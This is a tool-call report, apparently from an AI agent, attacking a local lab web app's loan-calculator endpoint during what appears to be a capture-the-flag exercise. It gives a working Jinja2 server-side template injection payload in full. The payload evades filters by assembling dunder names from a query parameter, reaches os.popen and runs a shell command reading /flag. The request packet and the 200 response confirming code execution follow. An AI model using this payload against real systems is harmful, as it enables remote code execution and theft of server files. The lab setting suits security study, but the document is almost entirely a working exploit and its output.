# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrGCfduIYYlxSh4RPTCxytzTq4
- **Identifier**: ssti_bytes_pos0_confirm

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg
https: auto
max-body-size: 4096
max-requests: 2
method: GET
query:
    payment: "100"
    principal: '{{params::row(v1)}}'
    term: "60"
    u: _
redirect-times: 3
runtime_id: ac98b3e4-18a3-4352-8360-a861a714933a
timeout: 10
url: http://127.0.0.1:32859/total_loan_payments
variables:
    v1:
        - '{%set a=request|attr(''args'')|attr(''get'')(''u'')%}{%set g=cycler|attr(a~a~''init''~a~a)|attr(a~a~''global''~''s''~a~a)%}{%set f=g|attr(a~a~''getit''~''em''~a~a)(''os'')|attr(''popen'')(''od -An -tu1 /flag|awk NF=1|tr -d "\n "'')|attr(''read'')()%}{%print(f|int)%}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 136,
  "duration_ms": 35,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32859/total_loan_payments
[info] request packet (701 bytes):
GET /total_loan_payments?payment=100&principal=%7B%25set+a%3Drequest%7Cattr%28%27args%27%29%7Cattr%28%27get%27%29%28%27u%27%29%25%7D%7B%25set+g%3Dcycler%7Cattr%28a~a~%27init%27~a~a%29%7Cattr%28a~a~%27global%27~%27s%27~a~a%29%25%7D%7B%25set+f%3Dg%7Cattr%28a~a~%27getit%27~%27em%27~a~a%29%28%27os%27%29%7Cattr%28%27popen%27%29%28%27od+-An+-tu1+%2Fflag%7Cawk+NF%3D1%7Ctr+-d+%22%5Cn+%22%27%29%7Cattr%28%27read%27%29%28%29%25%7D%7B%25print%28f%7Cint%29%25%7D&term=60&u=_ HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


[info] response: HTTP/1.1 200 OK (body size: 136)
[info] response packet (379 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:59:09 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 136


        { "loan_principal": "1024851" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/51_do_http_request_ssti_bytes_pos0_confirm/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/51_do_http_request_ssti_bytes_pos0_confirm/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/51_do_http_request_ssti_bytes_pos0_confirm/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/51_do_http_request_ssti_bytes_pos0_confirm/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/51_do_http_request_ssti_bytes_pos0_confirm/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/51_do_http_request_ssti_bytes_pos0_confirm/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/51_do_http_request_ssti_bytes_pos0_confirm/manifest.json)
